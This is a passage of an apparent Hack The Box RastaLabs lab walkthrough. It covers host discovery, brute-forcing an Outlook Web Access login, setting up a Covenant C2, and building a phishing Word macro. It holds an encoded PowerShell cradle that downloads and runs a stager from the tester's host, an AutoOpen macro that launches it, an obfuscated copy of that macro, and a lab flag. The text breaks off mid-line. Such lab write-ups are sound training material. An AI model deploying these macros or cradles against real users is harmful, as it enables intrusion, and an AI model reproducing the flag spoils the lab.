# rastalabs

> Imported from `/tmp/opencode/htb_archives/pro/RASTALABS_2021/NEW RASTALABS June 2021/Rasta/rastalabs.pdf`
> Category: `misc`

## Page 1

RastaLabs
RastaLabs
   Host Discovery
       10.10.110.2
       10.10.110.254
   Enumerating 10.10.110.254
       Brute-Forcing OWA
   Command & Control
   Creating the Macro
       Attempt 1
       Attempt 2
       Attempt 3
   User Shell on WS04
   WS04 to SRV01 (SYSTEM)
       Constrained Language Bypass (fail)
   ASRep Roasting
       PTH WInRM on WS05 (Unintentional)
   TQUINN on WS06
   Reassessing
   Revisiting ASREP
   KeePass
   ngodfrey_adm
   All LAPS Passwords
       WS01
       WS02
       WS03
       WS04
       WS05
       WS06
   Reassessing... again.
       WS02
   SQL01
   Reassessing, the trilogy.
   Poking GPOs
       Who can create a GPO?
       Who can link a GPO?
       Who can modify a GPO?
       Mapping the GPOs
   Abusing GPO
       Attempt 1
       Attempt 2
   File Server Post Exploitation
   Quickly owned the DC
Flag Hunting




The introduction:

   Welcome to RastaLabs!

   RastaLabs is an immersive Windows Active Directory environment, designed to be attacked
   as a means of learning and honing your engagement skills. Beating the lab will require a
   number of skills, including:

## Page 2

Phishing
         Local privilege escalation
         Persistence techniques
         Active Directory enumeration & exploitation
         A variety of lateral movement techniques
         Exploit development
         Creative thinking
         Patience & perseverance!

   The goal of the lab is to reach Domain Admin and collect all the flags.

   Are you 1337 enough?

More detail can be found here: https://static1.squarespace.com/static/5be0924cfcf7fd1f8cd5dfb
6/t/5be738704d7a9c5e1ee66103/1541879947370/RastaLabsInfo.pdf

The scope:

   Players will start in the RastaLabs DMZ network: 10.10.110.0/24. Your goal is to gain
   Domain Admin access to their core infrastructure in rastalabs.local.


Host Discovery
As per the scope, I'll nmap 10.10.110.0/24 :


  Nmap scan report for 10.10.110.2
  Host is up, received echo-reply ttl 64 (0.021s latency).
  Scanned at 2020-06-15 09:40:02 BST for 318s
  Not shown: 65533 closed ports
  Reason: 65533 resets
  PORT        STATE SERVICE               REASON            VERSION
  22/tcp      open    ssh                 syn-ack ttl 64 OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
  (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey:
  |   2048 92:be:dc:81:3c:34:22:93:c3:46:69:90:1c:85:a1:1a (RSA)
  | ssh-rsa
  AAAAB3NzaC1yc2EAAAADAQABAAABAQD8Hs5DK2fetDiFj9Eon2IEGIHjQ9IHz/y1CbpgQkvCdQkf7KMQ
  7FwuO2fMB1Ls4NfgSZDG3wV4uvyoh4yK5zPBKnBRrCzO9iX7Lh/tapFjmZPHhdxd+KX8r+P2ig6qukMP
  ticzRK71Yvds5alxl/FgQwf+Wb1lLnnhmXpNdx2WDiIERyex0xGtkXU6BORHo8OVzks7t7t29Dwi7Eg1
  xfXLx9Bnu+fpK/TWGSvAMz7Qu29FuRaI+4x1+LwLPUTNoOFCRA6PepZdWL/mWM0eYJL9v/WYZaKOCB8W
  VFLMEoL8FBSEfVgXgPHw+UfkvlQV9sC5+WwUfZorlbm6cFHvpjcL
  |   256 45:5d:2d:ed:2a:03:bd:fc:c5:a7:56:f6:c5:79:15:b6 (ECDSA)
  | ecdsa-sha2-nistp256
  AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBIGjoKXRcvzNlepBp8PJ0qYq/l5f
  PY2aMp6PoyFwl+8Q2hNLKpvB7yQH8BpERTYUEpq2aAUEG6GywiM7LRdgajU=
  |   256 ad:56:b5:fe:24:36:5d:f3:43:9d:40:b1:d5:42:7d:60 (ED25519)
  |_ssh-ed25519
  AAAAC3NzaC1lZDI1NTE5AAAAINLBDx4gYEpV/o04cYJn/u8x/ennzxUinmHefqQxTnqS
  443/tcp     open    https?              syn-ack ttl 64
  10050/tcp open      ssl/zabbix-agent? syn-ack ttl 64
  Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel


  Nmap scan report for 10.10.110.254
  Host is up, received syn-ack ttl 126 (0.021s latency).
  Scanned at 2020-06-15 09:40:03 BST for 317s
  Not shown: 65534 filtered ports
  Reason: 65534 no-responses

## Page 3

Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
  PORT      STATE SERVICE     REASON           VERSION
  80/tcp    open   http       syn-ack ttl 62   Apache httpd 2.4.29 ((Ubuntu))
  |_http-favicon: Unknown favicon MD5: 5E553264E21D3BCE155802A171DE06AE
  |_http-generator: Hugo 0.68.3
  | http-methods:
  |_   Supported Methods: GET POST OPTIONS HEAD
  |_http-server-header: Apache/2.4.29 (Ubuntu)
  |_http-title: RastaLabs
  443/tcp open     ssl/http syn-ack ttl 126 Microsoft IIS httpd 10.0
  |_http-favicon: Unknown favicon MD5: B1C7D8B6759A49ED9C399683F179B04C
  | http-methods:
  |_   Supported Methods: GET HEAD POST OPTIONS
  |_http-server-header: Microsoft-IIS/10.0
  | http-title: Outlook
  |_Requested resource was https://10.10.110.254/owa/auth/logon.aspx?
  url=https%3a%2f%2f10.10.110.254%2fowa%2f&reason=0
  | ssl-cert: Subject: commonName=mx01
  | Subject Alternative Name: DNS:mx01, DNS:mx01.rastalabs.local
  | Issuer: commonName=mx01
  | Public Key type: rsa
  | Public Key bits: 2048
  | Signature Algorithm: sha1WithRSAEncryption
  | Not valid before: 2017-10-15T14:05:13
  | Not valid after:       2022-10-15T14:05:13
  | MD5:    0618 3659 6c58 f268 07d5 7fa8 4a98 6ec7
  | SHA-1: 5888 ece6 0c32 4df3 621b 3ab2 dd9e 4620 8280 713e
  | -----BEGIN CERTIFICATE-----
  | MIIDBDCCAeygAwIBAgIQLKPOsHmyxoJCK6C/saBLYzANBgkqhkiG9w0BAQUFADAP
  | MQ0wCwYDVQQDEwRteDAxMB4XDTE3MTAxNTE0MDUxM1oXDTIyMTAxNTE0MDUxM1ow
  | DzENMAsGA1UEAxMEbXgwMTCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEB
  | APAqAKM5wmx+y+XYa7j+fLvcinhFyQsSEynC1AR2V+4heZ02UTdV1UIwnkI2CPqA
  | i9euMwUqrfFUhluIONFivZsn09G7t9yDOqv1NKzparulvfC212JImxTA2tAA4hBA
  | AKP2BAOfABgS7Wl6QO8rAbjfukojn2UnwZf2DHYLKJC3JQhbgPvmfZFBfpDBMlnl
  | FMATKPKo8FiWh6R6cERVfXd+9enCFhIMEsNJcZPLvo4GcNDKyW5Y+9/scAXFvMFa
  | ETIYVkgh95LLRqlORULs83rbmtmutExH1o1nwKndiRLEjLhQjSuPr+hqsXbtvZ8Y
  | Yu3/SPNhPJdBt1xTkrHsSm0CAwEAAaNcMFowDgYDVR0PAQH/BAQDAgWgMCUGA1Ud
  | EQQeMByCBG14MDGCFG14MDEucmFzdGFsYWJzLmxvY2FsMBMGA1UdJQQMMAoGCCsG
  | AQUFBwMBMAwGA1UdEwEB/wQCMAAwDQYJKoZIhvcNAQEFBQADggEBAACrE5I/Vst1
  | 2kFnD53KOOwzyG0+vhYN/4GTeBVn1R/YDAq0zB4sFpms6ae5ZhOmRCAsp59gst+0
  | 3nFOlq7bbRLRr196ai5JAOmi5gdqqPLEtvQGnHZCdy2dPOPbn9EHM/Blcf7IUwcZ
  | zwr/tDylQPQqzDPbwxDHl/U0XmFtnVWi+QxxIcerFPmUVZt8LNWIF7osbKednrXa
  | CQmHHLc8zX6pFGMf7Fhg6lD4GTLpW5TFIrQdG9UYyFBqChHJSTKUO3gHwPkXYeBf
  | xlaRgK4YORK3fjTE8wbl7EZQvRgGnEPXxLgyYUKkvQQrrMrXfERd5Z/DXcqQdPX7
  | EqKEw4SEOus=
  |_-----END CERTIFICATE-----
  |_ssl-date: 2020-06-15T08:44:33+00:00; +1m13s from scanner time.
  | tls-alpn:
  |    h2
  |_   http/1.1
  Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows


  Host script results:
  |_clock-skew: 1m12s


So, there are two hosts:

  1. 10.10.110.2

## Page 4

2. 10.10.110.254


10.10.110.2
Apparently, this has tcp/443 open. But, by browsing to: https://10.10.110.2/

It gives:


  Remote host terminated the handshake


And also:


  nc -nv 10.10.110.2 10050
  Connection to 10.10.110.2 10050 port [tcp/*] succeeded!
  help


I'll come back to this, maybe .


10.10.110.254
This host is weird.

It reports IIS AND Apache :


  80/tcp     open     http        syn-ack ttl 62   Apache httpd 2.4.29 ((Ubuntu))
  443/tcp open        ssl/http syn-ack ttl 126 Microsoft IIS httpd 10.0


However, the title on tcp/80 :


  |_http-title: RastaLabs


I have OWA : https://10.10.110.254/owa/auth/logon.aspx?replaceCurrent=1&url=https%3a%2f%2f1
0.10.110.254%2fowa%2f

And some users: http://10.10.110.254/about/

The users:


  Rhys Weston
  Eleanor Pugh
  Nic Godfrey
  Amber Hope
  Bradley Owen
  Tami Quinn


I don't know the domain for OWA, nor the username schema.


Enumerating 10.10.110.254
http://10.10.110.254/sitemap.xml reveals the hostname:


  <urlset>
  <url>
  <loc>http://web01.rastalabs.local/about/</loc>

## Page 5

<lastmod>2018-05-31T16:55:04+04:30</lastmod>
  </url>
  <url>
  <loc>http://web01.rastalabs.local/</loc>
  <lastmod>2018-06-27T14:06:09+04:30</lastmod>
  </url>
  <url>
  <loc>http://web01.rastalabs.local/</loc>
  <lastmod>2018-06-27T14:06:09+04:30</lastmod>
  </url>
  <url>
  <loc>http://web01.rastalabs.local/categories/</loc>
  </url>
  <url>
  <loc>http://web01.rastalabs.local/tags/</loc>
  </url>
  </urlset>


This can be added to /etc/hosts :


  10.10.110.254      web01.rastalabs.local


This also provides the domain I eluded to earlier: rastalabs.local .

Looking through the html , the version for Hugo is found:


  <meta name="generator" content="Hugo 0.68.3" />


Usernames can also be found in the source:


  <td><img src="/images/headshots/rweston.jpg" alt=""></td>


The usernames:


  rastalabs\rweston
  rastalabs\epugh
  rastalabs\ngodfrey
  rastalabs\ahope
  rastalabs\bowen
  rastalabs\tquinn


No passwords are known as of yet.


Brute-Forcing OWA
After sometime, I just started brute-forcing these users. I went for ahope first. I chose the
following request as it was the only one submitting the password:

## Page 6

POST /owa/auth.owa HTTP/1.1
  Host: 10.10.110.254
  User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:68.0) Gecko/20100101 Firefox/68.0
  Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
  Accept-Language: en-US,en;q=0.5
  Accept-Encoding: gzip, deflate
  Referer: https://10.10.110.254/owa/auth/logon.aspx?
  replaceCurrent=1&url=https%3a%2f%2f10.10.110.254%2fowa%2f
  Content-Type: application/x-www-form-urlencoded
  Content-Length: 139
  Connection: close
  Cookie: PrivateComputer=true; PBack=0
  Upgrade-Insecure-Requests: 1
  destination=https%3A%2F%2F10.10.110.254%2Fowa%2F&flags=4&forcedownlevel=0&userna
  me=rastalabs%5Cngodfrey&password=§&passwordText=&isUtf8=1


After sometime, I got this message:




The schema I used for brute-forcing was:


  <Month><Year>
  <Month><Year>!
  <Season><Year>
  <Season><Year>!


Then I an log in:




A flag was also found in tasks : RASTA{ph15h1n6_15_h4rdc0r3}

## Page 7

Command & Control
Now that I have access to something. I need a C2 because I want to do this lab quite sneaky (see
how long that lasts) as I did Cybernetics fairly aggressive. As I'm working with a friend who doesnt
have Cobalt Strike , we opted for Covenant.

Here is my listener config:




Likely to change as the VPN gets cycled.

NOTE: Covenant didnt last long.


Creating the Macro
I created a PowerShell Launcher in Covenant and hit Host and gave it the URL:
GruntHTTPStager.ps1 . Thats ready to go and this is the produced PowerShell :


  powershell -Sta -Nop -Window Hidden -EncodedCommand
  aQBlAHgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
  LgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMQAwAC4A
  MQA0AC4AMgA6ADQANAAzAC8ARwByAHUAbgB0AEgAVABUAFAAUwB0AGEAZwBlAHIALgBwAHMAMQAnACkA


Now I need a Macro . This is my base:

## Page 8

Sub DoStuff()
       Dim wsh As Object
       Set wsh = CreateObject("WScript.Shell")
       wsh.Run "powershell -Sta -Nop -Window Hidden -EncodedCommand
  aQBlAHgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
  LgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AMQAwAC4A
  MQA0AC4AMgA6ADQANAAzAC8ARwByAHUAbgB0AEgAVABUAFAAUwB0AGEAZwBlAHIALgBwAHMAMQAnACkA
  "
       Set wsh = Nothing
  End Sub


  Sub AutoOpen()
       DoStuff
  End Sub


This is cool, but I want to obfuscate it. I found this project, which I've never seen before. So, I'll
give it a shot. It has a few steps, and theyre documented here.

First, run the python3 script:


  python3 obfuscate.py ~/Dropbox/htb/pro-labs/rastalabs/logs/exec-ps.vba


This spits out:


  [INFO] VBA obfuscator - Thomas LEROY & Nicolas BONNET
  [INFO] Loaded the code.
  [INFO] Paste this in your VBA editor to add the Document Variable:
  ActiveDocument.Variables.Add Name:="vhlznFiMeZLapgNn",
  Value:="5ul0p0lycGfZHgZ4c8ZXScP5LYpv1q3vrl2nHe3HyH/5o0onegzYH/B/KHaUYG6B4nM1FZWw
  wPhxbLxYsqDhBROxZHnjpSHL7ooWMxPzKUolYRMe5dS4VxTe4b2g0XJfkdKj+63GWY1CmQGjHv7WwJUN
  CzB9DHB2qvLeDI6zUo+y1HjlKEVnlFGtqgf5K++RPTAY1mHecBZ0VmdmXffWykk5GB3v3CPEosKxMweg
  NbPFY2LkO7KD77d9QlkWid03WQnQfwQHx+0his1SAAfgFxHyPJQuWAaZ0t3+SnvPHfbeIMH+uIA1UXMX
  ICtTsstlQNyZRerJoRJT9zHiYs8CatPfxvy1kPGYut4qDYtGW9YNUG6VaTOkK1d/q9IOO7qDmktunLE4
  ouJcjV0wgZnYMxg="
  [INFO] Line 'GRxtKHxVbq.Run JxFUIfHFANF(Arr[...]' is too long.
  [INFO] Obfuscated the code.
  "Use this line to add the document variable to you file and then remove these
  comments."
  ActiveDocument.Variables.Add Name:="vhlznFiMeZLapgNn",
  Value:="5ul0p0lycGfZHgZ4c8ZXScP5LYpv1q3vrl2nHe3HyH/5o0onegzYH/B/KHaUYG6B4nM1FZWw
  wPhxbLxYsqDhBROxZHnjpSHL7ooWMxPzKUolYRMe5dS4VxTe4b2g0XJfkdKj+63GWY1CmQGjHv7WwJUN
  CzB9DHB2qvLeDI6zUo+y1HjlKEVnlFGtqgf5K++RPTAY1mHecBZ0VmdmXffWykk5GB3v3CPEosKxMweg
  NbPFY2LkO7KD77d9QlkWid03WQnQfwQHx+0his1SAAfgFxHyPJQuWAaZ0t3+SnvPHfbeIMH+uIA1UXMX
  ICtTsstlQNyZRerJoRJT9zHiYs8CatPfxvy1kPGYut4qDYtGW9YNUG6VaTOkK1d/q9IOO7qDmktunLE4
  ouJcjV0wgZnYMxg="
  Private AlDRBniirdEnW              As Boolean
  Private TUxQvcAVuDM(0 To 63)          As Byte
  Private mbGGQEBPMW((0+0) To (46 Xor 81)) As Byte
  Sub eQWidczGmv()
  Dim GRxtKHxVbq As Object
  Set GRxtKHxVbq = CreateObject(JxFUIfHFANF(Array(177),0) &
  JxFUIfHFANF(Array(((119 Xor 245)+(27 Xor 35)),(7+(11 Xor 27)),((53 Xor 97)+(4
  Xor 133)),32,(0+(2 Xor 0)),(3+(0 Xor 1)),73,(25 Xor 147),(29+89),((33 Xor 15)+(2
  Xor 55)),(15 Xor 27),(22 Xor 9)),1))

## Page 9

GRxtKHxVbq.Run JxFUIfHFANF(Array(182,((18 Xor 42)+(0 Xor 0)),(45+17),((149 Xor
55)+(0 Xor 4)),((53 Xor 188)+2),(52+42),(39+187),10),13) &
JxFUIfHFANF(Array(((66 Xor 248)+(0 Xor 0)),((83 Xor 245)+27),(21+(41 Xor 147)),
((0 Xor 0)+(27 Xor 152)),((2 Xor 1)+11),(66+(17 Xor 128)),(115+9),((68 Xor
128)+9),(162 Xor 72),(67+67),(15 Xor 31),137,(17+114),((46 Xor 73)+(0 Xor 0)),
(50+(36 Xor 26)),(10+(9 Xor 0)),(98+0),(23+(114 Xor 215)),(56+56),(37+98),((74
Xor 19)+(6 Xor 0)),((67 Xor 23)+12),(6+25),240, _
(3+1),(5 Xor 14),(120+119),(41+(71 Xor 222)),((43 Xor 103)+(9 Xor 27)),(90 Xor
42),(60+(51 Xor 12)),((14 Xor 22)+(17 Xor 207)),223,((28 Xor 46)+114),(64 Xor
221),((7 Xor 20)+2),(18+29),((4 Xor 98)+(18 Xor 127)),53,(83+140),193,143,
(51+46),51,208,53,(24+(30 Xor 61)),(140 Xor 3),((37 Xor 90)+101),((13 Xor
106)+2),(128 Xor 44),(138 Xor 37),195,((2 Xor 13)+(44 Xor 100)),(27+87),((13 Xor
3)+110),(48 Xor 130),((41 Xor 99)+34),126,(64+(35 Xor 7)),59,(0+(62 Xor 124)),
((39 Xor 101)+(5 Xor 31)), _
(66 Xor 148),((37 Xor 69)+(47 Xor 26)),(182 Xor 77),((10 Xor 61)+(1 Xor
49)),85,138,150,255,(86+(30 Xor 109)),(60 Xor 172),53,(45+(2 Xor 1)),(58+(146
Xor 4)),(6 Xor 142),(162 Xor 80),((32 Xor 23)+130),(160+(8 Xor 47)),(71+(15 Xor
79)),(11+(3 Xor 5)),(111 Xor 179),((0 Xor 0)+(3 Xor 0)),(53+(15 Xor 148)),64,
(105 Xor 136),81,(40 Xor 151),(84+61),149,(103 Xor 179),(90 Xor 51),(70+4),((40
Xor 26)+(8 Xor 55)),((1 Xor 0)+(1 Xor 6)),77,(11 Xor 61),21,235,((0 Xor
0)+168),143,(14+64),((1 Xor 7)+225), _
(112+(87 Xor 213)),((3 Xor 23)+(0 Xor 3)),((28 Xor 99)+(39 Xor 100)),(41+202),
((119 Xor 15)+(17 Xor 47)),(31 Xor 38),((101 Xor 198)+4),88,((1 Xor 3)+(2 Xor
0)),(30+(2 Xor 0)),(16+177),(0+(16 Xor 0)),((6 Xor 16)+(81 Xor 232)),(55 Xor
250),((20 Xor 35)+(4 Xor 10)),(110 Xor 167),106,((23 Xor 45)+114),(148+102),(38
Xor 90),((31 Xor 42)+71),(45+(16 Xor 66)),(42+(96 Xor 10)),(5 Xor 33),159,
(30+25),(38 Xor 8),(36+(17 Xor 0)),(27 Xor 41),(9 Xor 25),((9 Xor 17)+12),(23
Xor 63),182, _
((9 Xor 28)+(82 Xor 46)),189,8,91,((15 Xor 45)+(26 Xor 87)),(0 Xor 95),((0 Xor
17)+118),((3 Xor 48)+106),(98 Xor 6),(137 Xor 28),227,(136 Xor 31),(17 Xor 215),
(97 Xor 16),55,(205 Xor 44),(86+39),((175 Xor 105)+52),132,(1 Xor 3),(41 Xor
26),((79 Xor 30)+(41 Xor 124)),(33+45),(204 Xor 63),(28+(28 Xor 180)),(115+(3
Xor 26)),(214 Xor 32),((15 Xor 47)+22),3,24,(9+111),(10+190),154,(27+53),(4+(6
Xor 18)),109,((107 Xor 251)+(0 Xor 1)),(51 Xor 14),((41 Xor 7)+(0 Xor 6)),(47
Xor 105),143, _
(17+(12 Xor 151)),(25 Xor 121),(87 Xor 146),170,19,(83+35),(56 Xor 126),((0 Xor
149)+(14 Xor 0)),((14 Xor 46)+15),((1 Xor 47)+34),(160 Xor 31),109,213,89,
(12+13),(27+(19 Xor 57)),173,(61+86),(60+(26 Xor 78)),(20+155),(4+(7 Xor 0)),(4
Xor 8),(47+(52 Xor 107)),(79 Xor 17),(39+155),(85+(12 Xor 70)),109,(97 Xor 241),
(77 Xor 242),(20 Xor 156),193,(47+(65 Xor 6)),101,((8 Xor 0)+42),((6 Xor 9)+(30
Xor 85)),((29 Xor 95)+(4 Xor 1)),106,101,(81+(37 Xor 135)),(79 Xor 192),
(30+22),1,(124+22),216,4, _
((26 Xor 85)+65),136,(10+216),((1 Xor 35)+8),((0 Xor 0)+(13 Xor 31)),(134 Xor
35),70,((57 Xor 75)+(39 Xor 9)),((1 Xor 3)+25),((31 Xor 80)+(17 Xor 46)),(45+(12
Xor 17)),((0 Xor 15)+(25 Xor 41)),146,((6 Xor 1)+(117 Xor 195)),161,(146+(5 Xor
41)),((0 Xor 119)+14),(99 Xor 178),((66 Xor 39)+(49 Xor 126)),(141 Xor 114),
(231+(19 Xor 7)),136,107,((0 Xor 12)+67),222,(4 Xor 3),((7 Xor 15)+21),((76 Xor
197)+(6 Xor 8)),(28 Xor 80),5,25,(163+(11 Xor 63)),(3+86),((3 Xor 0)+(57 Xor
86)),227,(18 Xor 124),22, _
((0 Xor 2)+35),220,((3 Xor 37)+(9 Xor 99)),(2+96),122,(102 Xor 148),202,(57 Xor
226),(2+(1 Xor 4)),((5 Xor 0)+(1 Xor 5)),(149 Xor 75),(128 Xor 70),121,234,
(134+41),29,(30 Xor 222),(8 Xor 4),113,(24+(113 Xor 166)),(195+(14 Xor 27)),(22
Xor 141),((1 Xor 89)+0),(13+76)),21)
Set GRxtKHxVbq = Nothing
End Sub
Sub AutoOpen()
eQWidczGmv
End Sub

## Page 10

Public Function nQTKZCcufa(ByVal bFFhhcNWPMr As String) As Byte()
If Not AlDRBniirdEnW Then tpTXwbtSqkefJT
Dim lXBGhigIJw() As Byte: lXBGhigIJw = aAoquJMLPSUKgA(bFFhhcNWPMr)
Dim tCkABFcHsxEk As Long: tCkABFcHsxEk = UBound(lXBGhigIJw) + ((1 Xor 0)+(0 Xor
0))
If tCkABFcHsxEk Mod (0+(2 Xor 6)) <> ((0 Xor 0)+(0 Xor 0)) Then Err.Raise
vbObjectError, , ""
Do While tCkABFcHsxEk > 0
If lXBGhigIJw(tCkABFcHsxEk - ((0 Xor 0)+1)) <> Asc("=") Then Exit Do
tCkABFcHsxEk = tCkABFcHsxEk - (0+(1 Xor 0))
Loop
Dim fRoahFfTjuLFDg As Long: fRoahFfTjuLFDg = (tCkABFcHsxEk * ((2 Xor 0)+(1 Xor
0))) \ (0+4)
Dim fnYXeFlQqdEb() As Byte
ReDim fnYXeFlQqdEb((0 Xor 0) To fRoahFfTjuLFDg - 1) As Byte
Dim TcuWVtiFrV As Long
Dim pDxETvyBXkFbI As Long
Do While TcuWVtiFrV < tCkABFcHsxEk
Dim JkLvRgoahmlq As Byte: JkLvRgoahmlq = lXBGhigIJw(TcuWVtiFrV): TcuWVtiFrV =
TcuWVtiFrV + (1 Xor 0)
Dim tsncYvtvsJYXVL As Byte: tsncYvtvsJYXVL = lXBGhigIJw(TcuWVtiFrV): TcuWVtiFrV
= TcuWVtiFrV + (1+(0 Xor 0))
Dim OTxfxxacsUapXC As Byte: If TcuWVtiFrV < tCkABFcHsxEk Then OTxfxxacsUapXC =
lXBGhigIJw(TcuWVtiFrV): TcuWVtiFrV = TcuWVtiFrV + ((1 Xor 0)+0) Else
OTxfxxacsUapXC = Asc("A")
Dim GatXkxxxfIxs As Byte: If TcuWVtiFrV < tCkABFcHsxEk Then GatXkxxxfIxs =
lXBGhigIJw(TcuWVtiFrV): TcuWVtiFrV = TcuWVtiFrV + (1+(0 Xor 0)) Else
GatXkxxxfIxs = Asc("A")
If JkLvRgoahmlq > ((75 Xor 23)+(7 Xor 36)) Or tsncYvtvsJYXVL > (69 Xor 58) Or
OTxfxxacsUapXC > ((38 Xor 102)+63) Or GatXkxxxfIxs > ((86 Xor 10)+(7 Xor 36))
Then _
Err.Raise vbObjectError, , ""
Dim JtbRvodOIUBfQ As Byte: JtbRvodOIUBfQ = mbGGQEBPMW(JkLvRgoahmlq)
Dim vBDMbrmAxvF As Byte: vBDMbrmAxvF = mbGGQEBPMW(tsncYvtvsJYXVL)
Dim XoImOScbKy As Byte: XoImOScbKy = mbGGQEBPMW(OTxfxxacsUapXC)
Dim uzDbzewpWkFu As Byte: uzDbzewpWkFu = mbGGQEBPMW(GatXkxxxfIxs)
If JtbRvodOIUBfQ > ((4 Xor 51)+(2 Xor 10)) Or vBDMbrmAxvF > (45 Xor 18) Or
XoImOScbKy > 63 Or uzDbzewpWkFu > (4+(16 Xor 43)) Then _
Err.Raise vbObjectError, , ""
Dim jTclJkxTnFO As Byte: jTclJkxTnFO = (JtbRvodOIUBfQ * 4) Or (vBDMbrmAxvF \
&H10)
Dim xiCTtbNfcMQt As Byte: xiCTtbNfcMQt = ((vBDMbrmAxvF And &HF) * &H10) Or
(XoImOScbKy \ 4)
Dim PdRxeZyTDAtt As Byte: PdRxeZyTDAtt = ((XoImOScbKy And (1+(1 Xor 3))) * &H40)
Or uzDbzewpWkFu
fnYXeFlQqdEb(pDxETvyBXkFbI) = jTclJkxTnFO: pDxETvyBXkFbI = pDxETvyBXkFbI + ((0
Xor 1)+0)
If pDxETvyBXkFbI < fRoahFfTjuLFDg Then fnYXeFlQqdEb(pDxETvyBXkFbI) =
xiCTtbNfcMQt: pDxETvyBXkFbI = pDxETvyBXkFbI + ((1 Xor 0)+0)
If pDxETvyBXkFbI < fRoahFfTjuLFDg Then fnYXeFlQqdEb(pDxETvyBXkFbI) =
PdRxeZyTDAtt: pDxETvyBXkFbI = pDxETvyBXkFbI + (0+1)
Loop
nQTKZCcufa = fnYXeFlQqdEb
End Function
Private Sub tpTXwbtSqkefJT()
Dim SUxDoorYWuaM As Integer, MjqkCYlxNqZili As Integer
MjqkCYlxNqZili = (0+0)

## Page 11

For SUxDoorYWuaM = Asc("A") To Asc("Z"): TUxQvcAVuDM(MjqkCYlxNqZili) =
  SUxDoorYWuaM: MjqkCYlxNqZili = MjqkCYlxNqZili + ((0 Xor 0)+1): Next
  For SUxDoorYWuaM = Asc("a") To Asc("z"): TUxQvcAVuDM(MjqkCYlxNqZili) =
  SUxDoorYWuaM: MjqkCYlxNqZili = MjqkCYlxNqZili + (0 Xor 1): Next
  For SUxDoorYWuaM = Asc("0") To Asc("9"): TUxQvcAVuDM(MjqkCYlxNqZili) =
  SUxDoorYWuaM: MjqkCYlxNqZili = MjqkCYlxNqZili + (1 Xor 0): Next
  TUxQvcAVuDM(MjqkCYlxNqZili) = Asc("+"): MjqkCYlxNqZili = MjqkCYlxNqZili + 1
  TUxQvcAVuDM(MjqkCYlxNqZili) = Asc("/"): MjqkCYlxNqZili = MjqkCYlxNqZili + 1
  For MjqkCYlxNqZili = (0+(0 Xor 0)) To 127: mbGGQEBPMW(MjqkCYlxNqZili) = (4+(16
  Xor 235)): Next
  For MjqkCYlxNqZili = ((0 Xor 0)+0) To (14+49):
  mbGGQEBPMW(TUxQvcAVuDM(MjqkCYlxNqZili)) = MjqkCYlxNqZili: Next
  AlDRBniirdEnW = True
  End Sub
  Private Function aAoquJMLPSUKgA(ByVal bFFhhcNWPMr As String) As Byte()
  Dim vBDMbrmAxvF() As Byte: vBDMbrmAxvF = bFFhhcNWPMr
  Dim mDHChqyqKx As Long: mDHChqyqKx = (UBound(vBDMbrmAxvF) + ((1 Xor 0)+0)) \ (1
  Xor 3)
  If mDHChqyqKx = 0 Then aAoquJMLPSUKgA = vBDMbrmAxvF: Exit Function
  Dim XoImOScbKy() As Byte
  ReDim XoImOScbKy((0+(0 Xor 0)) To mDHChqyqKx - 1) As Byte
  Dim XLoLQYJZziZ As Long
  For XLoLQYJZziZ = ((0 Xor 0)+(0 Xor 0)) To mDHChqyqKx - 1
  Dim SUxDoorYWuaM As Long: SUxDoorYWuaM = vBDMbrmAxvF((0 Xor 2) * XLoLQYJZziZ) +
  256 * CLng(vBDMbrmAxvF(2 * XLoLQYJZziZ + 1))
  If SUxDoorYWuaM >= (131+(33 Xor 92)) Then SUxDoorYWuaM = Asc("?")
  XoImOScbKy(XLoLQYJZziZ) = SUxDoorYWuaM
  Next
  aAoquJMLPSUKgA = XoImOScbKy
  End Function
  Private Function JxFUIfHFANF(vqFivjpztWGi As Variant, YqzYVcQnXV As Integer)
  Dim lKJMWReESmiBP As String
  Dim IpKuWzQCCTsc() As Byte
  IpKuWzQCCTsc = nQTKZCcufa(ActiveDocument.Variables("vhlznFiMeZLapgNn"))
  lKJMWReESmiBP = ""
  For MjqkCYlxNqZili = LBound(vqFivjpztWGi) To UBound(vqFivjpztWGi)
  lKJMWReESmiBP = lKJMWReESmiBP & Chr(IpKuWzQCCTsc(MjqkCYlxNqZili+YqzYVcQnXV) Xor
  vqFivjpztWGi(MjqkCYlxNqZili))
  Next
  JxFUIfHFANF = lKJMWReES


I've saved that to obfuscated.out

The note on the repo is:

   ⚠ Pay attention to the first two lines!

   ⚠ It is necessary to add a document variable to the word document before pasting the
   code. You can dispose of the first two lines once it has been executed once on the Word
   document.

Presumably, its referring to these lines:

## Page 12

ActiveDocument.Variables.Add Name:="vhlznFiMeZLapgNn",
  Value:="5ul0p0lycGfZHgZ4c8ZXScP5LYpv1q3vrl2nHe3HyH/5o0onegzYH/B/KHaUYG6B4nM1FZWw
  wPhxbLxYsqDhBROxZHnjpSHL7ooWMxPzKUolYRMe5dS4VxTe4b2g0XJfkdKj+63GWY1CmQGjHv7WwJUN
  CzB9DHB2qvLeDI6zUo+y1HjlKEVnlFGtqgf5K++RPTAY1mHecBZ0VmdmXffWykk5GB3v3CPEosKxMweg
  NbPFY2LkO7KD77d9QlkWid03WQnQfwQHx+0his1SAAfgFxHyPJQuWAaZ0t3+SnvPHfbeIMH+uIA1UXMX
  ICtTsstlQNyZRerJoRJT9zHiYs8CatPfxvy1kPGYut4qDYtGW9YNUG6VaTOkK1d/q9IOO7qDmktunLE4
  ouJcjV0wgZnYMxg="
  ActiveDocument.Variables.Add Name:="vhlznFiMeZLapgNn",
